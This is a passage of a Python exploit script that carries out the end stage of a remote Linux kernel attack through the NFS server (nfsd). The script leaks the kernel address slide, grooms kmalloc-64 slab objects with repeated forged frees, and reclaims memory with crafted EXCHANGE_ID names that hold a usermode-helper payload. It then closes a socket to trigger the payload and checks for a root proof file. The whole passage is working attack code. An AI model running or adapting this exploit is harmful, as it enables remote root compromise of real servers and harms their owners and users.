            rec("victim_skip", k=k, why=str(info))
            continue
        ch.map_offsets(sid, offmap)
        rec("map", k=k, mapped=len(offmap), anchor=info.get("anchor"),
            anchor_off=hx(info.get("anchor_off")), records=info.get("records"))
        if KCX.on:
            sl = KCX.sess(sid)
            if sl:
                kaddrs = [KCX.q(sl + 176 + 8 * q) for q in range(SLOTS)]
                base = kaddrs[0] & ~0xFFF
                mism = [q for q in range(SLOTS)
                        if (kaddrs[q] - base) != offmap.get(q) or
                        (kaddrs[q] & ~0xFFF) != base]
                rec("kc_map_check", k=k, bad=mism, n=len(mism),
                    wire_ok=not mism,
                    page_shared=len({a & ~0xFFF for a in kaddrs}) == 1)
        slide, sv = vote_windows(ch, sid, offmap)
        if slide is not None:
            rec("victim_pick", k=k, sid=sid.hex(), slide=hx(slide),
                truth=hx(_slide_truth()), info=sv)
            break
        log("[S] victim %d: no slide vote (%.0f%%)" % (k, 100.0))
    forced = os.environ.get("TF_SLIDE_FORCE", "")
    if forced:
        # INSTRUMENT ONLY: exercise the end-game with the true slide and no
        # lottery.  A remote-only run never sets this.
        slide = _slide_truth() if forced == "truth" else int(forced, 0)
        rec("slide_forced", slide=hx(slide), src=forced,
            truth=hx(_slide_truth()))
        Z.need(slide is not None, "TF_SLIDE_FORCE=truth needs kallsyms")
    Z.need(slide is not None, "no slide after %d victim(s): %s", maxv, sv)
    # ---- 2. triplet from the 0x60-class anchor of the SAME victim -------
    try:
        ot, w, t = pick_anchor(ch, sid, offmap)
    except (Z.Abort, C2.Refuse) as exc:
        rec("anchor_skip", why=str(exc)[:200])
        ot = None
    if t is None:
        # last victim unusable: rebuild up to 3 more times
        for k2 in range(3):
            try:
                sid = build_victim(ch, args, index=maxv + k2)
                offmap, blob0, info = wire_map(ch, sid)
                if offmap is None:
                    continue
                ch.map_offsets(sid, offmap)
                ot, w, t = pick_anchor(ch, sid, offmap)
                if t is not None:
                    break
            except (Z.Abort, C2.Refuse) as exc:
                rec("victim_skip", k=maxv + k2, why=str(exc)[:200])
    Z.need(t is not None, "no usable triplet anchor on any victim")
    blob, w, t = gradient_blob(ch, sid, offmap, ot)
    if KCX.on:
        sl = KCX.sess(sid)
        if sl:
            base = KCX.q(sl + 176) & ~0xFFF
            mem = KCX.read(base + ot + OOB, 0x1000 - ot - OOB)
            n = sum(1 for a, b in zip(blob[:len(mem)], mem) if a == b)
            rec("kc_blob", anchor=hx(ot), window=len(mem), exact=n,
                frac=round(n / max(1, len(mem)), 5))
    trips, gis = triplets_from_blob(blob, offmap, ot)
    rec("triplets", anchor=hx(ot), n=len(trips),
        list_=[dict(P=hx(x["P"]), offs=[hx(o) for o in x["offs"]],
                    idx=x["idx"]) for x in trips[:8]], n_gi=len(gis))
    extra = 0
    while not trips and extra < int(os.environ.get("TF_TRIP_EXTRA", "6")):
        extra += 1
        rec("trip_retry", k=extra)
        try:
            sid = build_victim(ch, args, index=900 + extra)
        except (Z.Abort, C2.Refuse) as exc:
            rec("victim_skip", k=900 + extra, why=str(exc)[:160])
            continue
        offmap2, _b2, _i2 = wire_map(ch, sid)
        if offmap2 is None:
            continue
        offmap = offmap2
        ch.map_offsets(sid, offmap)
        ot, w, t = pick_anchor(ch, sid, offmap)
        if t is None:
            continue
        blob, w, t = gradient_blob(ch, sid, offmap, ot)
        trips, gis = triplets_from_blob(blob, offmap, ot)
        rec("triplets", anchor=hx(ot), n=len(trips), n_gi=len(gis), retry=extra)
    Z.need(trips, "no three consecutive live group_info in the window")
    trip = None
    if KCX.on:
        for cand in trips:
            live = True
            for g in (cand["P"], cand["P"] + 0x40, cand["P"] + 0x80):
                raw = KCX.read(g, 8)
                live &= struct.unpack_from("<I", raw, 4)[0] == 14
            if live:
                trip = cand
                break
    if trip is None:
        trip = trips[0]
    P = trip["P"]
    jP = trip["idx"][0]
    rec("trip_target", P=hx(P), gis=[hx(P), hx(P + 0x40), hx(P + 0x80)],
        offs=[hx(o) for o in trip["offs"]], idx=trip["idx"],
        same_page=len({g & ~0xFFF for g in (P, P + 0x40, P + 0x80)}) == 1,
        page_off=hx(P & 0xFFF),
        kc_live=(None if not KCX.on else [
            struct.unpack_from("<I", KCX.read(g, 8), 4)[0]
            for g in (P, P + 0x40, P + 0x80)]))
    cb = C2.KTEXT + slide + C2.CUMH_OFF
    sh = C2.KTEXT + slide + C2.SH_OFF
    name_A, name_S, name_T = M.build_payload(
        P, cb, sh, CMD.encode(), links="self",
        stamp=(P >> 8) & 0xFF or 0x5A, wait=M.UMH_WAIT_PROC, probe_ngroups=2)
    ngA = struct.unpack_from("<I", name_A, 4)[0]
    gidsA = list(struct.unpack_from("<%dI" % ngA, name_A, 8))
    rec("payloads", cmd=CMD, cb=hx(cb), path=hx(sh),
        A=name_A.hex(), S=name_S.hex(), T=name_T.hex(),
        ngroups_A=ngA, gids_A=gidsA)

    # ---- 3. the four (w,t) pairs used for the two kfree(P) rounds --------
    excl = set(trip["idx"]) | {w, t}
    pairs = free_pairs(ch, sid, offmap, excl, 2)
    rec("free_plan", pairs=[dict(w=a, t=b) for a, b in pairs],
        triplet_idx=trip["idx"], anchor=[w, t])

    # ---- 4. pre-connect the sockets (a TCP setup allocates kmalloc-64) ---
    stats = ch.stats
    X = Z.Transport(HOST, PORT, stats, "X")
    NM = [Z.Transport(HOST, PORT, stats, "nm%d" % i) for i in range(3)]
    GX = Z.Transport(HOST, PORT, stats, "gate")
    log("[T] sockets pre-connected: X + 3 names + gate")

    # ---- 5. gate: P must be allocated right now -------------------------
    GATE_GIDS = [0x5B5B0002]
    xid(GX, owner_name(0x6A6E0001, GATE_GIDS), label="gate_name")
    m0, _ = oracle(ch, sid, w, t, P, 0x7777, 0x8888, GATE_GIDS, "gate0")
    if m0:
        rec("gate0", ok=False, why="P was already free: a name landed in it")
        return 2
    rec("gate0", ok=True, why="P does not hold the gate pattern")

    # ---- 6. free P (the triplet slot's own 14-gid group_info) ------------
    stf, qf, tried = free_slot(ch, sid, jP, "freeP")
    rec("freeP", status=stf, seqid=hx(qf), tried=tried)
    Z.need(stf == Z.E_OK, "free of P failed (%s)" % Z.status_name(stf))
    if KCX.on:
        raw = KCX.read(P, CN)
        fp = struct.unpack_from("<Q", raw, C64_FREEPTR)[0]
        rec("kc_freeP", freed=(not KCX.canon(fp) and fp != 0), fp=hx(fp),
            page=KCX.page(P), raw=raw.hex())

    # ---- 7. MARCH: allocate names until one lands in P ------------------
    MG = [0x5D5D0004]
    hit_at = None
    for k in range(MARCH_BUDGET):
        xid(GX, owner_name(0x7C7D0000 + k, MG), label="march_name")
        hit, _ = oracle(ch, sid, w, t, P, 0x7777, 0x8888, MG, "march%d" % k)
        if hit:
            hit_at = k + 1
            break
    rec("march", allocations=hit_at, budget=MARCH_BUDGET, P=hx(P),
        page=(hx(P & 0xFFF)),
        kc_page=(KCX.page(P) if KCX.on else None))
    if hit_at is None:
        # the page was never re-activated: the conn request below can still
        # land at P if the page was the CPU slab at the free; the post-gate
        # decides.  (TF_MARCH_STRICT=1 makes this fatal.)
        rec("march_miss", budget=MARCH_BUDGET, fatality=(
            os.environ.get("TF_MARCH_STRICT", "0") in ("1", "yes", "true")))
        if os.environ.get("TF_MARCH_STRICT", "0") in ("1", "yes", "true"):
            return 3
    if KCX.on:
        rec("kc_march_hit", raw=KCX.read(P, CN).hex())

    # ---- 8. free P again (2 stores, non-DESTROY): head=C1, P second -----
    fw, ft = pairs[0]
    rec("free_pair", w=fw, t=ft)
    stk = kfree_via_forge(ch, sid, fw, ft, P, "freeP2")
    Z.need(stk == Z.E_OK, "second free of P -> %s", Z.status_name(stk))
    if KCX.on:
        raw = KCX.read(P, CN)
        fp = struct.unpack_from("<Q", raw, C64_FREEPTR)[0]
        rec("kc_freeP2", freed=(not KCX.canon(fp) and fp != 0), fp=hx(fp))

    # ---- 9. the conn: SEQUENCE on X, AUTH_UNIX 14 gids -------------------
    # request order: groups_alloc(14) takes the transient conn chunk C1,
    # then nfsd4_sequence's alloc_conn() takes P.
    ch.cn.seq += 1
    cred = Z.cred_unix(0, 0, sorted(0x9000 + 0x11 * i for i in range(14)),
                       host=b"tf2b")
    stc = X.call(Z.compound(b"", [Z.op_sequence(ch.carrier, ch.cn.seq, 0, 0)]),
                 cred=cred, label="conn")[0]
    rec("conn_seq", status=stc, carrier=ch.carrier.hex(), seqid=ch.cn.seq,
        auth="unix/14gids")
    Z.need(stc == Z.E_OK, "SEQUENCE on X -> %s" % Z.status_name(stc))
    time.sleep(0.02)
    if KCX.on:
        raw = KCX.read(P, CN)
        cb_ = struct.unpack_from("<Q", raw, 0x28)[0]
        xp = struct.unpack_from("<Q", raw, 0x10)[0]
        nx = struct.unpack_from("<Q", raw, 0x18)[0]
        pr = struct.unpack_from("<Q", raw, 0x20)[0]
        ses = struct.unpack_from("<Q", raw, 0x30)[0]
        rec("kc_conn", P_is_conn=(cb_ == SYMS.get("nfsd4_conn_lost")),
            cb=hx(cb_), conn_lost_sym=hx(SYMS.get("nfsd4_conn_lost")),
            xp=hx(xp), nx=hx(nx), pr=hx(pr),
            self_link=(nx == pr == xp + C2.XPT_USERS_OFF) if xp else False,
            head_next=hx(KCX.q(xp + C2.XPT_USERS_OFF)) if KCX.canon(xp) else None,
            session=hx(ses), sid_match=(bool(KCX.canon(ses)) and
                                        KCX.read(ses + 56, 16) == ch.carrier),
            head_is_u=(KCX.q(xp + C2.XPT_USERS_OFF) == P + 0x18)
            if KCX.canon(xp) else None,
            raw=raw.hex())

    # ---- 10. free P+0x80, P+0x40 (their own slot creds), P (forge) ------
    for g, jj in ((P + 0x80, trip["idx"][2]), (P + 0x40, trip["idx"][1])):
        st, q, tr = free_slot(ch, sid, jj, "free%#x" % g)
        rec("free_desc", addr=hx(g), idx=jj, status=st, seqid=hx(q),
            tried=len(tr))
        Z.need(st == Z.E_OK, "free of %#x failed (%s)", g, Z.status_name(st))
    stk = kfree_via_forge(ch, sid, pairs[1][0], pairs[1][1], P, "freeP3")
    Z.need(stk == Z.E_OK, "third free of P -> %s", Z.status_name(stk))
    if KCX.on:
        for g in (P + 0x80, P + 0x40, P):
            raw = KCX.read(g, CN)
            fp = struct.unpack_from("<Q", raw, C64_FREEPTR)[0]
            rec("kc_post_free", addr=hx(g),
                freed=(not KCX.canon(fp) and fp != 0), fp=hx(fp),
                word4=hx(struct.unpack_from("<I", raw, 4)[0]))

    # ---- 11. one decoy name (the transient conn chunk) + 3 payloads ----
    DEC = [0x5E5E0005]
    stx, ost = xid(GX, owner_name(0x6D700001, DEC), label="decoy")
    rec("decoy", status=ost)
    # ---- 12. three owner names, LIFO: A(P), S(P+40), T(P+80) ------------
    for k, (nm, lab) in enumerate(((name_A, "A"), (name_S, "S"),
                                   (name_T, "T"))):
        stx, ost = xid(NM[k], nm, label="name_" + lab)
        rec("reclaim", label=lab, rpc=stx, status=ost, name=nm.hex())
        Z.need(ost in (0, None), "EXCHANGE_ID %s -> %s", lab, ost)
    if KCX.on:
        for g, nm, lab in ((P, name_A, "A"), (P + 0x40, name_S, "S"),
                           (P + 0x80, name_T, "T")):
            raw = KCX.read(g, CN)
            rec("kc_place", label=lab, addr=hx(g), exact=(raw == nm),
                eq=sum(1 for a, b in zip(raw, nm) if a == b), raw=raw.hex())

    # ---- 11. the wire gate on chunk A (layout_A is probe-friendly) -------
    mA, stA = oracle(ch, sid, w, t, P, 0x7777, 0x8888, gidsA, "post_A")
    mX, stX = oracle(ch, sid, w, t, P + 0x40, 0x7777, 0x8888, gidsA, "post_x")
    rec("post_gate", A_at_P=mA, crossed_at_P40=mX,
        statuses=[stA, stX], ok=bool(mA) and not mX)
    if not mA:
        rec("post_gate", ok=False, why="name_A is not at P: the LIFO reclaim "
            "missed")
        return 5

    # ---- 12. trigger -----------------------------------------------------
    if NO_TRIGGER:
        rec("trigger", skipped=True)
        return 0
    log("[T] closing socket X (XPT_CLOSE -> svc_delete_xprt -> call_xpt_users)")
    X.close()
    t_trig = time.time()
    proof = None
    for _ in range(60):
        time.sleep(0.1)
        if os.path.exists(PROOF):
            try:
                with open(PROOF) as fh:
                    txt = fh.read().strip()
            except OSError:
                continue
            if txt:
                proof = txt
                break
    rec("trigger", closed=True, latency=round(time.time() - t_trig, 3),
        proof=proof)
    NM and [s.close() for s in NM]
    GX.close()
    if proof:
        log("[ROOT] proof:\n%s" % proof)
    return 0 if proof else 6


def _slide_truth():
    if not SYMS or "_text" not in SYMS:
        return None
    return SYMS["_text"] - C2.KTEXT


def run_bigwin(ch, args):
    """How far can one replay read?  arm the TOP slot with a forged datalen."""
    ch.p0()
    sid = build_victim(ch, args)
    offmap, blob0, info = wire_map(ch, sid)
    Z.need(offmap is not None, "no wire map: %s", info)
    ch.map_offsets(sid, offmap)
    ot, w, t = pick_anchor(ch, sid, offmap, min_above=0)
    Z.need(t is not None, "no top anchor")
    ch.arm_candidate(sid, w)
    st, body, full = replay(ch, sid, t, label="bigwin")
    rec("bigwin", anchor=hx(ot), datalen=ARM_DATALEN, status=st,
        name=Z.status_name(st), reply=len(full), body=len(body))
    if st != Z.E_REPLAY_CACHE or len(full) < 5000:
        return 1
    blob = full[80:]
    lo, hi = 0xffffffff80000000, 0xffffffffc0000000
    n_txt = sum(1 for i in range(0, len(blob) - 8, 8)
                if lo <= struct.unpack_from("<Q", blob, i)[0] < hi)
    rec("bigwin_scan", bytes=len(blob), text_words=n_txt)
    if KCX.on:
        sl = KCX.sess(sid)
        base = KCX.q(sl + 176) & ~0xFFF
        start = base + ot + OOB
        mem = KCX.read(start, min(len(blob), 0x8000))
        n = sum(1 for a, b in zip(blob[:len(mem)], mem) if a == b)
        rec("bigwin_kc", window=len(mem), exact=n,
            frac=round(n / max(1, len(mem)), 5),
            pages=round(len(mem) / 4096.0, 2))
        # how many text words in the next 4 pages?
        raw = KCX.read(start, 0x4000)
        rec("bigwin_kc_pages", pages=4,
            text_words=sum(1 for i in range(0, 0x4000 - 8, 8)
                           if lo <= struct.unpack_from("<Q", raw, i)[0] < hi))
    if len(blob) > 5000:
        sl_, info = Z.vote_slide(blob, ch.p.slide_profile, blind=False)
        rec("bigwin_vote", slide=None if sl_ is None else hx(sl_),
            hits=info.get("best_hits"), words=info.get("n_words"),
            reason=info.get("reason"), truth=hx(_slide_truth()))
    return 0


def run_march(ch, args):
    """Mission step 6: the walking law, measured from the wire only.
    free(P) -> EXCHANGE_ID names until the groups_equal oracle sees P."""
    sid = build_victim(ch, args)
    offmap, blob0, info = wire_map(ch, sid)
    Z.need(offmap is not None, "no wire map: %s", info)
    ch.map_offsets(sid, offmap)
    blob, w, t = gradient_blob(ch, sid, offmap, ANCHOR)
    trips, gis = triplets_from_blob(blob, offmap, ANCHOR)
    Z.need(trips, "no triplet in the window")
    P = trips[0]["P"]
    jP = trips[0]["idx"][0]
    rec("march_target", P=hx(P), page_off=hx(P & 0xFFF), n=len(trips))
    gids = [0x5D5D0004]
    MX = Z.Transport(HOST, PORT, ch.stats, "march")
    stf, qf, tried = free_slot(ch, sid, jP, "freeP")
    Z.need(stf == Z.E_OK, "free of P failed (%s)", tried)
    if KCX.on:
        raw = KCX.read(P, CN)
        rec("kc_march_free", page=KCX.page(P), raw=raw.hex())
    for k in range(MARCH_BUDGET):
        xid(MX, owner_name(0x7C7D0000 + k, gids), label="march_name")
        hit, _ = oracle(ch, sid, w, t, P, 0x7777, 0x8888, gids, "march%d" % k)
        if hit:
            rec("march", allocations=k + 1, P=hx(P), page_off=hx(P & 0xFFF),
                truth_page_inuse=(KCX.page(P) if KCX.on else None))
            MX.close()
            return 0
    rec("march", allocations=None, budget=MARCH_BUDGET, P=hx(P),
        kc_page=(KCX.page(P) if KCX.on else None))
    MX.close()
    return 1


def main():
    log("[*] tf_live_endgame host=%s:%d mode=%s kc=%s boot=%s jsonl=%s"
        % (HOST, PORT, MODE, KCX.on, BOOT_ID, JSONL))
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=SLOTS,
                      nfsd_threads=256, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=DISC_MARKS)
    ch = Z5.SafeChain(p, log=log, fill=FILL, sacrifice=SAC, guard=GUARD)
    rec("env", host=HOST, port=PORT, mode=MODE, kc=KCX.on, fill=FILL,
        guard=GUARD, sac=SAC, anchor=hx(ANCHOR), cmd=CMD, proof=PROOF,
        page_offset_base=hx(PAGE_OFF), vmemmap_base=hx(VMEMMAP),
        text=hx(SYMS.get("_text")), slide_truth=hx(_slide_truth()))
    rc = 9
    try:
        if MODE in ("march", "probe"):
            rc = run_march(ch, None)
        elif MODE == "bigwin":
            rc = run_bigwin(ch, None)
        else:
            rc = run_endgame(ch, None)
    except Exception as exc:                                # noqa: BLE001
        import traceback
        traceback.print_exc()
        rec("abort", error=repr(exc))
        rc = 1
    finally:
        rec("done", rc=rc, rpc=ch.stats, marks=ch.marks, arms=ch.arms,
            probes=ch.probes)
    return rc


if __name__ == "__main__":
    sys.exit(main())
